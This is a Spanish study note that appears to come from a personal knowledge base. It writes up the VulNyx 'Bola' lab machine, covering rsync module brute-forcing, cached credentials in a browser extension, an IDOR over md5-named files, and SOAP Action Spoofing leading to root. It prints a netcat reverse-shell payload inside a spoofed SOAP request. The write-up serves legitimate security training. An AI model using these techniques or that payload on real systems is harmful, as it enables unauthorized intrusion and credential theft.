---
tipo: fuente
autor: "VulNyx"
url: "https://vulnyx.com/"
formato: máquina
leido: 
aliases:
  - VulNyx Bola
  - Bola
tags:
  - dominio/web
  - plataforma/linux
---

# @vulnyx-bola

## De qué va

Máquina **Bola** de VulNyx (Linux, Media, orientada a CBBH). Cadena **web → root** de APIs: `rsync` filtra una extensión con creds, un **IDOR/BOLA** por nombre md5 da otra cred, y el RCE sale de **SOAP Action Spoofing** sobre un WSDL interno.

## Cadena en una línea

`/.well-known/openid-configuration` lista usuarios → **rsync** (873) con `list=no` → `rsync-brute` halla módulo `extensions` → extensión Firefox con creds en caché → login → **BOLA/IDOR**: `download.php?filename=md5(usuario)` da el PDF de `d4t4s3c` con pass admin + puerto interno **9000** → `ssh d4t4s3c` → `ssh -L 9000` → servidor **WSDL** SOAP → **SOAP Action Spoofing** (header `SOAPAction: ExecuteCommand` sobre operación `LoginRequest` sin restricción) → RCE → shell root.

## Foothold — rsync, extensión Firefox y BOLA

> **Técnica:** [[CWE-200 - Exposure of Sensitive Information to an Unauthorized Actor]] · [[rsync - enumeración y brute de módulos]] · [[MOC - Broken access control]] · [[Control de acceso - IDOR]]
>
> 1. `/.well-known/openid-configuration` filtra `d4t4s3c`, `jackie0x17`, `ct0l4`. `rsync rsync://bola.nyx/` no lista (`list=no`) → `rsync-brute` halla módulo `extensions` con un PDF + `password_manager.zip`.
> 2. Instalo la extensión en Firefox (`about:debugging`) → creds en caché → login al portal.
> 3. **BOLA/IDOR:** los PDF se nombran `md5(usuario)`. `download.php?filename=<md5(d4t4s3c)>` da un PDF con la pass de admin + el puerto interno **9000**.
> 4. **Confirma:** `ssh d4t4s3c` con esa pass.

^foothold

## RCE — WSDL + SOAP Action Spoofing

> **Técnica:** [[Reenvío de puertos local y remoto]] · [[SOAP - WSDL enumeración]] · [[SOAP Action Spoofing - bypass de autorización]]
>
> 1. `ssh -L 9000:127.0.0.1:9000 d4t4s3c@...` → servidor **WSDL** (`/wsdl`) con operaciones `Login` y `ExecuteCommand`.
> 2. `ExecuteCommand` dice "solo red interna". El servicio decide la operación por el **header `SOAPAction`**, no por el body: pongo `SOAPAction: ExecuteCommand` pero el body llama a `LoginRequest` (sin restricción) con `<cmd>`:
>    ```
>    SOAPAction: ExecuteCommand
>    <LoginRequest><cmd>busybox nc <ip> 4444 -e bash</cmd></LoginRequest>
>    ```
> 3. **Confirma:** reverse shell (root, el servicio SOAP corre elevado).

^rce

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[rsync - enumeración y brute de módulos]] · [[Control de acceso - IDOR]] · [[SOAP Action Spoofing - bypass de autorización]] (`probado:` → fecha real **solo si lo corrí**, `contexto: vulnyx-bola`)
- [ ] Candidato a zettel: **SOAP Action Spoofing** — si el servicio enruta por el header `SOAPAction` y no por el body, invocás una operación restringida desde otra permitida. Enlace naranja arriba.
- [ ] Candidato a zettel: **IDOR con identificador hasheado** (`md5(username)`) — probar hashear otros usuarios enumerados. Enlace naranja arriba.

## Notas

Box de APIs (CBBH). Lecciones transferibles: `rsync` con `list=no` se **bruteforcea** por módulo; un identificador en **md5/base64** sigue siendo IDOR si derivás del nombre de usuario; y **SOAP Action Spoofing** evade un check de "solo interno" porque el ruteo por `SOAPAction` desacopla la operación real de la declarada en el body.
